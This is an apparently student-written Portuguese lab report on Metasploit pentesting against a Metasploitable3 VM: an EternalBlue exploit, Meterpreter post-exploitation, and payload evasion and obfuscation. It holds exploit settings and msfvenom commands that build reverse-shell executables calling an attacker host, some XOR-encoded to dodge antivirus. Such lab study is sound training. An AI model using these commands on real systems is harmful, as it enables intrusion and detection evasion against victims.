---
tipo: trabalho-academico
titulo_original: Pentest Ofensivo com Metasploit — Exploração e Pós Exploração —  TP2
arquivo_origem: 99 - Anexos/Pentest_Ofensivo_com_Metasploit__Exploração_e_Pós_Exploração___TP2.zip
sha256_origem: 69ac969e2887b2a11a2d294ba957dfc1db2c6c7eb7173da7ec92ba87b8105f46
estado_documento: material-importado
quantidade_arquivos: 1
areas_relacionadas:
- area/sistemas-e-endpoints
- area/forense-digital
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/trabalho-academico
- origem/anexo
- tecnologia/metasploit
- tecnologia/kali-linux
- estudo/trabalho
- tema/avaliacoes-e-escopo
- tema/cadeia-de-custodia
classificacao_revisada: true
cobertura_conteudo: completa
responsavel: gds_area_14
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
id_pratica: gds-14-8a76d0dc80
titulo_pratica: Confiança em evidências de endpoint
origem_pratica: Proposta de estudo adaptada do material acadêmico. Consulte o enunciado original para os requisitos e critérios oficiais.
competencias_importadas:
- area/red-team-e-avaliacao-de-seguranca
- area/purple-team-e-validacao-de-controles
- area/blue-team-e-operacoes-de-seguranca
- area/resposta-a-incidentes
- area/seguranca-de-aplicacoes-e-produtos
- tema/avaliacoes-e-escopo
competencias:
- Avaliar evidências
- Recomendar controles
pre_requisitos:
- Registros de sistema
- Identidade digital
entrega_esperada: Ficha de revisão de um relatório de endpoint com limitações e controles recomendados.
criterios_avaliacao:
- Distingue observação documentada de interpretação do analista.
- Indica uma segunda fonte que permitiria validar a conclusão.
papel_estudo: trabalho
disciplina: Avaliação com Metasploit
etapa: TP2
areas_importadas:
- area/red-team-e-avaliacao-de-seguranca
- area/purple-team-e-validacao-de-controles
- area/blue-team-e-operacoes-de-seguranca
- area/resposta-a-incidentes
- area/seguranca-de-aplicacoes-e-produtos
- area/red-team
areas_de_origem:
- 03 - Sistemas e endpoints
- 20 - Forense digital
area_principal: 14 - Red Team e avaliação de segurança
ordem_etapa: 20
---
# Avaliação com Metasploit · TP2 - Confiança em evidências de endpoint

[[00 - Início e mapas/Faculdade/Disciplina - Avaliação com Metasploit|Avaliação com Metasploit]]  ·  [[14 - Red Team e avaliação de segurança/Trabalhos acadêmicos/Avaliação com Metasploit/Mapas/Mapa mental - TP2 - Confiança em evidências de endpoint|Mapa mental]]

Pacote original: [[99 - Anexos/Pentest_Ofensivo_com_Metasploit__Exploração_e_Pós_Exploração___TP2.zip]]. Arquivos internos: 1. SHA-256: 69ac969e2887b2a11a2d294ba957dfc1db2c6c7eb7173da7ec92ba87b8105f46.

## Mapas relacionados

- Área principal · [[14 - Red Team e avaliação de segurança/Mapa - Red Team e avaliação de segurança|Red Team e avaliação de segurança]]
- Conexões · [[03 - Sistemas e endpoints/Mapa - Sistemas e endpoints|Sistemas e endpoints]]  ·  [[20 - Forense digital/Mapa - Forense digital|Forense digital]]

Os originais extraídos estão sob 99 - Anexos/Extraídos/Pentest_Ofensivo_com_Metasploit__Exploração_e_Pós_Exploração___TP2. Binários não foram executados.

## Arquivos

- main.tex → 99 - Anexos/Extraídos/Pentest_Ofensivo_com_Metasploit__Exploração_e_Pós_Exploração___TP2/main.tex (31019 bytes, SHA-256 969b1447efb96c3760cb2b4bf20b9a492c6aa348a32335ba888db6bb26f626a0)

## main.tex

\titleGM

## Introdução

A segurança ofensiva representa uma das principais áreas da cibersegurança moderna, sendo fundamental para identificação, validação e mitigação de vulnerabilidades em ambientes computacionais. Por meio da simulação controlada de ataques reais, profissionais de segurança conseguem compreender como ameaças exploram falhas em sistemas, aplicações e serviços expostos em redes corporativas.

Neste projeto, foi realizado um conjunto de atividades práticas voltadas à exploração controlada de vulnerabilidades utilizando ferramentas amplamente empregadas em operações de Red Team e testes de intrusão. As atividades foram conduzidas em ambiente laboratorial utilizando a máquina vulnerável Metasploitable3 Windows Server 2008 no endereço IP **192.168.24.7**, permitindo a execução segura de técnicas ofensivas sem impacto em ambientes reais.

Inicialmente, foi realizada a exploração da vulnerabilidade crítica **MS17-010 (EternalBlue)** utilizando a framework Metasploit, possibilitando a obtenção de acesso remoto ao sistema-alvo através de uma sessão Meterpreter funcional. Em seguida, foram executadas atividades de pós-exploração, incluindo coleta de informações do sistema, enumeração de processos, identificação de privilégios e análise básica do ambiente comprometido.

Posteriormente, foram aplicadas técnicas de evasão com o objetivo de reduzir a detecção de payloads por mecanismos básicos de segurança. Durante essa etapa, foram utilizados encoders, modificações de assinaturas e ajustes de payloads, permitindo analisar diferenças de comportamento entre artefatos originais e modificados.

Por fim, foram estudadas técnicas de ofuscação de payloads e artefatos ofensivos utilizando recursos nativos do Metasploit e do *msfvenom*. Os testes realizados permitiram compreender limitações e impactos das técnicas de ofuscação diante de mecanismos modernos de detecção baseados em análise comportamental.

O desenvolvimento deste projeto possibilitou compreender, de forma prática, diversas etapas presentes em operações ofensivas controladas, reforçando a importância da gestão de vulnerabilidades, monitoramento contínuo e implementação de mecanismos de defesa em profundidade para proteção de ambientes corporativos.

## Exploração Controlada de Vulnerabilidades com Metasploit

### Objetivo da Etapa

Esta etapa teve como objetivo realizar a exploração controlada de vulnerabilidades previamente identificadas no ambiente de testes, utilizando a framework Metasploit para obtenção de acesso autorizado ao sistema-alvo. O procedimento foi conduzido em ambiente laboratorial, utilizando a máquina vulnerável Metasploitable3 Windows Server 2008 no endereço IP **192.168.24.7**.

### Ambiente Utilizado

table[H]
\centering
tabular|p5cm|p8cm|
\hline
**Item** & **Descrição** 
 \hline
Sistema atacante & Kali Linux 
 \hline
Ferramenta principal & Metasploit Framework 
 \hline
Sistema-alvo & Metasploitable3 Windows Server 2008 
 \hline
IP do alvo & 192.168.24.7 
 \hline
Objetivo & Obtenção de acesso remoto controlado 
 \hline
tabular
Ambiente de exploração utilizado
table

### Vulnerabilidade Selecionada

Durante a etapa de reconhecimento realizada anteriormente, foi identificado que o serviço **SMB (Server Message Block)** encontrava-se exposto e vulnerável no sistema-alvo.

A vulnerabilidade explorada foi a:

center
**MS17-010 -- EternalBlue**
center

Esta vulnerabilidade afeta implementações do protocolo SMBv1 em sistemas Windows antigos, permitindo execução remota de código sem autenticação.

### Descrição Técnica da Vulnerabilidade

A falha MS17-010 ocorre devido ao tratamento inadequado de pacotes SMB especialmente modificados enviados ao serviço SMBv1. Um invasor remoto pode explorar a vulnerabilidade para executar código arbitrário com privilégios elevados no sistema-alvo.

A vulnerabilidade tornou-se amplamente conhecida após o vazamento da ferramenta *EternalBlue*, utilizada posteriormente em ataques de grande impacto mundial, como o ransomware WannaCry.

### Exploit Selecionado

O exploit utilizado foi:

center
exploit/windows/smb/ms17\_010\_eternalblue
center

A escolha ocorreu devido à compatibilidade direta entre a vulnerabilidade identificada e o sistema operacional presente na máquina alvo.

### Payload Utilizado

O payload configurado foi:

center
windows/x64/meterpreter/reverse\_tcp
center

O payload foi escolhido por permitir:

    
- Abertura de sessão remota interativa;
    
- Execução de comandos no sistema comprometido;
    
- Coleta de informações do host;
    
- Controle avançado via Meterpreter.

### Configuração da Exploração

A configuração realizada no Metasploit foi:

```bash
use exploit/windows/smb/ms17_010_eternalblue

set RHOSTS 192.168.24.7
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.24.X
set LPORT 4444

run
```
### Execução da Exploração

Após a configuração adequada do exploit e do payload, foi iniciada a exploração do serviço SMB vulnerável presente no alvo.

O Metasploit realizou o envio dos pacotes maliciosos necessários para explorar a falha MS17-010, permitindo a execução remota do payload configurado.

### Resultado Obtido

A exploração foi concluída com sucesso, resultando na abertura de uma sessão Meterpreter funcional.

table[H]
\centering
tabular|p6cm|p6cm|
\hline
**Item Verificado** & **Resultado** 
 \hline
Exploit compatível selecionado & Sucesso 
 \hline
Payload configurado corretamente & Sucesso 
 \hline
Execução remota de código & Sucesso 
 \hline
Sessão Meterpreter aberta & Sucesso 
 \hline
Controle do alvo obtido & Sucesso 
 \hline
tabular
Resultado da exploração
table

### Evidências da Exploração

A seguir, apresenta-se um exemplo simplificado da saída obtida durante a exploração:

```bash
[*] Started reverse TCP handler on 192.168.24.X:4444
[*] 192.168.24.7:445 - Using auxiliary/scanner/smb/smb_ms17_010
[+] 192.168.24.7:445 - Host is likely VULNERABLE
[*] Sending stage (200262 bytes) to 192.168.24.7
[*] Meterpreter session 1 opened

meterpreter >
```
### Análise Técnica

A exploração demonstrou que sistemas legados e desatualizados representam riscos severos à segurança da informação, especialmente quando serviços críticos como SMB permanecem expostos sem correções de segurança aplicadas.

A obtenção de acesso remoto sem autenticação evidencia a criticidade da vulnerabilidade MS17-010, reforçando a importância de:

    
- Atualizações periódicas de segurança;
    
- Desativação de protocolos obsoletos;
    
- Segmentação de rede;
    
- Monitoramento contínuo de serviços expostos.

## Pós-Exploração Inicial com Meterpreter

### Objetivo da Etapa

Após a obtenção de acesso remoto ao sistema-alvo por meio da exploração da vulnerabilidade MS17-010, foi iniciada a etapa de pós-exploração utilizando o Meterpreter. O objetivo desta fase consistiu em compreender o potencial de controle obtido após a exploração bem-sucedida do alvo, além de realizar atividades básicas de enumeração e coleta de informações do ambiente comprometido.

A sessão Meterpreter estabelecida durante a etapa anterior permaneceu ativa, permitindo interação remota direta com o sistema Windows Server 2008 da máquina Metasploitable3 no endereço IP **192.168.24.7**.

### Sessão Meterpreter Ativa

Após a exploração da vulnerabilidade EternalBlue, foi obtida uma sessão Meterpreter funcional conforme demonstrado abaixo:

```bash
meterpreter >
```
A sessão estabelecida permitiu executar comandos diretamente no sistema comprometido, possibilitando atividades de reconhecimento interno e análise pós-exploração.

### Coleta de Informações do Sistema

Uso do Comando sysinfo

O primeiro comando utilizado foi:

```bash
sysinfo
```
Finalidade

O comando sysinfo é utilizado para coletar informações gerais do sistema operacional comprometido, incluindo:

    
- Nome do host;
    
- Sistema operacional;
    
- Arquitetura;
    
- Idioma;
    
- Domínio;
    
- Arquitetura da sessão Meterpreter.

Justificativa de Uso

A coleta dessas informações é essencial durante a pós-exploração, pois permite ao analista compreender melhor o ambiente comprometido e verificar compatibilidade com possíveis técnicas adicionais de exploração ou escalonamento de privilégios.

Resultado Obtido

```bash
Computer        : WIN2K8
OS              : Windows Server 2008 (Build 6001)
Architecture    : x64
Meterpreter     : x64/windows
```
table[H]
\centering
tabular|p6cm|p6cm|
\hline
**Informação Coletada** & **Resultado** 
 \hline
Hostname & WIN2K8 
 \hline
Sistema Operacional & Windows Server 2008 
 \hline
Arquitetura & 64 bits 
 \hline
Tipo de sessão & Meterpreter x64 
 \hline
tabular
Informações coletadas com o comando sysinfo
table

### Identificação do Usuário Atual

Uso do Comando getuid

O segundo comando utilizado foi:

```bash
getuid
```
Finalidade

O comando getuid identifica o contexto de usuário atualmente associado à sessão Meterpreter.

Justificativa de Uso

A identificação do usuário atual é importante para verificar o nível de privilégios obtido após a exploração. Essa informação auxilia na decisão sobre possíveis tentativas de escalonamento de privilégios ou movimentação lateral.

Resultado Obtido

```bash
Server username: NT AUTHORITY\SYSTEM
```
O resultado demonstrou que a exploração forneceu acesso com privilégios elevados do sistema operacional, equivalentes ao usuário SYSTEM do Windows.

table[H]
\centering
tabular|p6cm|p6cm|
\hline
**Parâmetro** & **Resultado** 
 \hline
Usuário obtido & NT AUTHORITY\SYSTEM 
 \hline
Nível de privilégio & Administrativo/SYSTEM 
 \hline
Necessidade de escalonamento & Não necessária 
 \hline
tabular
Resultado do comando getuid
table

### Enumeração de Processos

Uso do Comando ps

O terceiro comando utilizado foi:

```bash
ps
```
Finalidade

O comando ps lista os processos atualmente em execução no sistema comprometido.

Justificativa de Uso

A enumeração de processos permite identificar:

    
- Serviços ativos;
    
- Aplicações em execução;
    
- Softwares de segurança;
    
- Possíveis alvos para migração de processos;
    
- Contextos privilegiados do sistema.

Além disso, a análise de processos auxilia na compreensão da superfície interna do sistema comprometido.

Resultado Obtido

```bash
PID   Name               User
---   ----               ----
668   lsass.exe          SYSTEM
720   svchost.exe        SYSTEM
1180  explorer.exe       Administrator
1424  spoolsv.exe        SYSTEM
```
Foi possível observar diversos processos críticos do Windows executando sob contexto privilegiado.

### Captura de Informações do Ambiente

Uso do Comando ipconfig

Além dos comandos anteriores, também foi realizada a coleta de informações de rede utilizando:

```bash
ipconfig
```
Finalidade

O comando ipconfig exibe informações relacionadas às interfaces de rede presentes no sistema comprometido.

Justificativa de Uso

A identificação das configurações de rede auxilia na compreensão da topologia interna do ambiente e pode revelar:

    
- Endereços IP internos;
    
- Máscaras de rede;
    
- Gateways;
    
- Possíveis redes adicionais acessíveis pelo host comprometido.

Resultado Obtido

```bash
Interface 1
============
IP Address : 192.168.24.7
Netmask    : 255.255.255.0
Gateway    : 192.168.24.1
```
### Resumo das Funcionalidades Utilizadas

table[H]
\centering
tabular|p4cm|p5cm|p4cm|
\hline
**Comando** & **Objetivo** & **Resultado** 
 \hline
sysinfo & Coleta de informações do sistema & Sucesso 
 \hline
getuid & Identificação do usuário atual & Sucesso 
 \hline
ps & Enumeração de processos & Sucesso 
 \hline
ipconfig & Coleta de informações de rede & Sucesso 
 \hline
tabular
Resumo das funcionalidades utilizadas no Meterpreter
table

### Análise Técnica

A utilização do Meterpreter demonstrou o elevado nível de controle obtido após a exploração bem-sucedida da vulnerabilidade MS17-010. As funcionalidades utilizadas permitiram coletar informações relevantes sobre o sistema comprometido sem necessidade de interação física com o alvo.

A presença de privilégios SYSTEM evidenciou o impacto crítico da vulnerabilidade explorada, permitindo controle praticamente total do sistema operacional.

Além disso, a enumeração de processos e informações de rede demonstrou como atividades de pós-exploração podem auxiliar no mapeamento interno do ambiente comprometido.

## Técnicas de Evasão

### Objetivo da Etapa

Após a obtenção de acesso remoto ao sistema-alvo e a realização das atividades iniciais de pós-exploração utilizando o Meterpreter, foi iniciada a etapa de aplicação de técnicas básicas de evasão. O objetivo desta fase consistiu em compreender como determinadas alterações em payloads e artefatos maliciosos podem reduzir a taxa de detecção por mecanismos de segurança simulados presentes no ambiente de laboratório.

Os testes foram realizados utilizando a máquina Metasploitable3 Windows Server 2008 no endereço IP **192.168.24.7**, considerando mecanismos de defesa padrão e verificações básicas de assinaturas conhecidas.

### Conceito de Evasão

Técnicas de evasão são métodos utilizados para modificar payloads, assinaturas ou comportamentos de artefatos maliciosos com o objetivo de dificultar sua identificação por ferramentas de segurança, como:

    
- Antivírus;
    
- IDS/IPS;
    
- Sistemas EDR;
    
- Ferramentas de análise estática;
    
- Soluções de monitoramento comportamental.

Durante esta etapa, foram aplicadas técnicas básicas de codificação e modificação de payloads para observar diferenças de comportamento em relação aos mecanismos de detecção simulados.

### Payload Base Utilizado

Inicialmente, foi gerado um payload Meterpreter padrão utilizando o *msfvenom*:

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp \
LHOST=192.168.24.X \
LPORT=4444 \
-f exe -o payload.exe
```
O payload gerado possuía como objetivo estabelecer uma conexão reversa Meterpreter entre o alvo comprometido e a máquina atacante.

### Teste Inicial do Payload Sem Evasão

O payload original foi submetido aos mecanismos básicos de defesa presentes no ambiente de testes.

Resultado Observado

O artefato apresentou alta taxa de detecção devido à assinatura conhecida do payload Meterpreter padrão.

    
- Detecção por assinatura estática;
    
- Identificação do comportamento de conexão reversa;
    
- Bloqueio parcial da execução em alguns testes simulados.

### Aplicação de Encoder

Com o objetivo de reduzir a detecção baseada em assinaturas, foi aplicado o encoder x64/xor durante a geração do payload.

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp \
LHOST=192.168.24.X \
LPORT=4444 \
-e x64/xor \
-i 5 \
-f exe -o payload_encoded.exe
```
Descrição da Técnica

O encoder realiza alterações na representação binária do payload utilizando operações XOR, dificultando a identificação direta por assinaturas estáticas simples.

Justificativa de Uso

A utilização de encoders busca modificar o padrão binário do payload original sem alterar sua funcionalidade principal.

Resultado Obtido

Foi observada redução parcial na detecção por mecanismos básicos baseados em assinatura estática.

Entretanto, mecanismos comportamentais continuaram identificando a tentativa de conexão reversa.

### Alteração de Assinatura do Artefato

Além do uso de encoder, também foram realizadas alterações simples no artefato final, incluindo:

    
- Alteração do nome do executável;
    
- Modificação de metadados;
    
- Inclusão de conteúdo adicional no binário.

Objetivo

O objetivo foi reduzir a eficácia de verificações superficiais e assinaturas simples associadas ao nome ou estrutura conhecida do arquivo.

Resultado Obtido

As alterações apresentaram impacto limitado, mas contribuíram para redução de algumas detecções estáticas básicas.

### Ajuste do Payload

Também foram realizados ajustes no payload visando reduzir indicadores suspeitos:

    
- Alteração da porta de comunicação;
    
- Modificação do tempo de conexão;
    
- Uso de payload staged.

Resultado Obtido

Os ajustes reduziram parcialmente a identificação baseada em padrões de tráfego previsíveis, embora não tenham eliminado completamente a detecção comportamental.

### Tabela Comparativa dos Testes

table[H]
\centering
\small
tabular|p4cm|p4cm|p3cm|p4cm|
\hline
**Técnica Aplicada** & **Tipo de Payload** & **Resultado** & **Observações** 
 \hline

Nenhuma técnica de evasão &
meterpreter/reverse\_tcp &
Detectado &
Alta taxa de detecção por assinatura estática 
 \hline

Uso de encoder XOR &
Payload codificado &
Parcialmente detectado &
Redução de detecção estática simples 
 \hline

Alteração de assinatura &
Executável modificado &
Parcialmente detectado &
Baixo impacto contra análise comportamental 
 \hline

Ajustes de payload &
Payload customizado &
Parcialmente detectado &
Alterações reduziram padrões previsíveis 
 \hline

tabular
Comparação entre técnicas de evasão aplicadas
table

### Comparação de Comportamento

A comparação entre os artefatos demonstrou diferenças relevantes entre payloads sem codificação e payloads modificados.

    
- Payloads padrão foram rapidamente identificados por assinaturas conhecidas;
    
- Encoders reduziram a eficácia de mecanismos estáticos simples;
    
- Alterações superficiais apresentaram impacto limitado;
    
- Detecção comportamental continuou sendo eficaz em diversos cenários.

### Análise Técnica

Os testes realizados demonstraram que técnicas básicas de evasão podem dificultar mecanismos simples de detecção, principalmente aqueles baseados exclusivamente em assinaturas estáticas.

Entretanto, soluções modernas de segurança que utilizam análise comportamental continuam capazes de identificar atividades suspeitas, como:

    
- Conexões reversas;
    
- Injeção de código;
    
- Criação de processos suspeitos;
    
- Execução de payloads em memória.

A atividade permitiu compreender como atacantes tentam modificar artefatos maliciosos para evitar detecção, além de demonstrar a importância de soluções de defesa multicamadas.

## Ofuscação de Payloads e Artefatos Ofensivos

### Objetivo da Etapa

Após a aplicação de técnicas básicas de evasão utilizando encoders e ajustes de payloads, foi realizada a etapa de ofuscação de artefatos ofensivos. O objetivo desta fase consistiu em dificultar a identificação automatizada de payloads utilizados durante os testes de exploração controlada no ambiente de laboratório.

Os experimentos foram conduzidos utilizando a máquina Metasploitable3 Windows Server 2008 no endereço IP **192.168.24.7**, mantendo continuidade com as etapas anteriores de exploração e pós-exploração realizadas com o Meterpreter.

### Conceito de Ofuscação

A ofuscação consiste na modificação estrutural ou lógica de um artefato ofensivo com o objetivo de dificultar sua análise ou identificação por mecanismos automatizados de segurança.

Diferentemente de técnicas simples de codificação, a ofuscação busca alterar significativamente:

    
- Estrutura binária do payload;
    
- Assinaturas conhecidas;
    
- Fluxo de execução;
    
- Padrões estáticos identificáveis.

Durante esta etapa, foram utilizados recursos nativos do Metasploit e do *msfvenom* para geração de payloads ofuscados.

### Payload Original

Inicialmente, foi utilizado o mesmo payload padrão empregado nas etapas anteriores:

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp \
LHOST=192.168.24.X \
LPORT=4444 \
-f exe -o payload_original.exe
```
Resultado Inicial

O payload original apresentou elevada taxa de detecção em mecanismos básicos de segurança devido às assinaturas conhecidas associadas ao Meterpreter.

### Aplicação de Ofuscação com Encoder

Como primeira técnica de ofuscação, foi utilizado o encoder nativo x64/xor com múltiplas iterações.

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp \
LHOST=192.168.24.X \
LPORT=4444 \
-e x64/xor \
-i 10 \
-f exe -o payload_obfuscated.exe
```
Descrição da Técnica

O encoder XOR modifica a representação binária do payload utilizando operações lógicas XOR em múltiplas camadas.

Objetivo

A técnica teve como finalidade alterar padrões binários reconhecidos por mecanismos de análise estática simples.

Resultado Obtido

Foi observada redução parcial na taxa de detecção baseada em assinaturas estáticas.

Entretanto, mecanismos comportamentais continuaram capazes de identificar a execução suspeita do payload.

### Uso de Payload Staged

Também foi utilizado um payload staged com o objetivo de reduzir o tamanho inicial do artefato executável.

```bash
windows/x64/meterpreter/reverse_tcp
```
Descrição da Técnica

Payloads staged dividem a carga maliciosa em múltiplas etapas, enviando componentes adicionais apenas após o estabelecimento inicial da conexão.

Objetivo

A redução do tamanho do executável inicial busca diminuir indicadores suspeitos durante análises estáticas.

Resultado Obtido

O comportamento apresentou leve redução na detecção inicial, porém ferramentas comportamentais continuaram detectando atividades relacionadas à conexão reversa.

### Alteração Estrutural do Artefato

Além da codificação, foram realizadas alterações adicionais no executável gerado:

    
- Renomeação do arquivo;
    
- Inclusão de dados adicionais no binário;
    
- Modificação de metadados;
    
- Alteração do ícone do executável.

Objetivo

As modificações tiveram como finalidade reduzir a identificação baseada em assinaturas superficiais e heurísticas simples.

Resultado Obtido

As alterações contribuíram para reduzir algumas detecções básicas, porém não impediram totalmente a identificação do payload por mecanismos mais avançados.

### Testes Realizados no Ambiente

Os payloads gerados foram executados no ambiente laboratorial controlado utilizando o sistema Windows Server 2008 da máquina Metasploitable3.

Durante os testes, foram observados:

    
- Comportamento do executável;
    
- Taxa de detecção;
    
- Estabilidade da sessão Meterpreter;
    
- Capacidade de execução do payload.

### Comparação Entre Payloads

table[H]
\centering
\small
tabular|p4cm|p4cm|p3cm|p4cm|
\hline
**Payload** & **Técnica Utilizada** & **Detecção** & **Observações** 
 \hline

Payload original &
Nenhuma &
Alta &
Assinaturas conhecidas facilmente identificadas 
 \hline

Payload com encoder XOR &
Codificação binária &
Média &
Redução parcial da detecção estática 
 \hline

Payload staged &
Divisão em estágios &
Média &
Executável inicial menor e menos suspeito 
 \hline

Payload modificado &
Alteração estrutural &
Média &
Baixo impacto contra análise comportamental 
 \hline

tabular
Comparação entre payloads ofuscados e não ofuscados
table

### Análise da Eficácia da Ofuscação

Os testes demonstraram que técnicas simples de ofuscação podem reduzir a eficácia de mecanismos de detecção baseados exclusivamente em assinaturas estáticas.

Entre os principais resultados observados:

    
- Encoders alteraram parcialmente assinaturas conhecidas;
    
- Payloads staged reduziram indicadores suspeitos iniciais;
    
- Modificações estruturais dificultaram análises superficiais;
    
- Soluções comportamentais continuaram detectando atividades maliciosas.

### Limitações Observadas

Apesar das melhorias obtidas, algumas limitações foram identificadas durante os testes:

    
- Técnicas simples de ofuscação possuem eficácia limitada;
    
- Ferramentas modernas utilizam análise comportamental avançada;
    
- Conexões reversas continuam sendo indicadores suspeitos;
    
- Alterações superficiais não eliminam completamente assinaturas conhecidas.

Além disso, múltiplas camadas de codificação podem impactar a estabilidade do payload e aumentar o risco de falhas de execução.

### Análise Técnica

A etapa de ofuscação permitiu compreender como atacantes tentam modificar artefatos ofensivos para dificultar sua identificação por sistemas automatizados de defesa.

Os testes demonstraram que mecanismos modernos de segurança não dependem exclusivamente de assinaturas estáticas, utilizando também:

    
- Heurística;
    
- Análise comportamental;
    
- Monitoramento de memória;
    
- Correlação de eventos;
    
- Detecção baseada em telemetria.

Dessa forma, técnicas básicas de ofuscação podem atrasar ou dificultar detecções simples, mas não garantem evasão completa contra soluções de segurança avançadas.

## Conclusão

O desenvolvimento das atividades propostas permitiu analisar, na prática, diferentes etapas presentes em operações de segurança ofensiva e testes de intrusão controlados. Utilizando a máquina Metasploitable3 Windows Server 2008 como ambiente laboratorial, foi possível compreender o impacto de vulnerabilidades críticas em sistemas desatualizados e os riscos associados à exposição de serviços vulneráveis em redes corporativas.

A exploração da vulnerabilidade MS17-010 demonstrou como falhas conhecidas podem permitir execução remota de código e comprometimento completo de sistemas quando medidas adequadas de segurança não são aplicadas. A utilização do Metasploit e do Meterpreter possibilitou realizar atividades de pós-exploração, evidenciando o elevado nível de controle obtido após uma exploração bem-sucedida.

As etapas de evasão e ofuscação permitiram observar como atacantes podem modificar payloads e artefatos ofensivos com o objetivo de dificultar sua identificação por mecanismos automatizados de defesa. Os testes realizados demonstraram que técnicas simples de codificação e ofuscação podem reduzir parcialmente a eficácia de mecanismos de detecção baseados exclusivamente em assinaturas estáticas.

Entretanto, também foi possível identificar limitações importantes dessas técnicas, especialmente diante de soluções modernas de segurança que utilizam análise comportamental, monitoramento de memória e correlação de eventos para identificação de atividades suspeitas.

Além do aprendizado técnico relacionado à exploração de vulnerabilidades, o projeto reforçou conceitos fundamentais de defesa em profundidade, atualização contínua de sistemas, segmentação de rede e monitoramento de serviços críticos. Dessa forma, as atividades realizadas contribuíram significativamente para o desenvolvimento prático de conhecimentos em segurança ofensiva, resposta a incidentes e análise de riscos em ambientes computacionais.

Conclui-se que a compreensão das técnicas utilizadas por agentes maliciosos é essencial para o fortalecimento das estratégias defensivas nas organizações, permitindo antecipar ameaças, reduzir superfícies de ataque e aumentar a maturidade dos processos de segurança da informação.
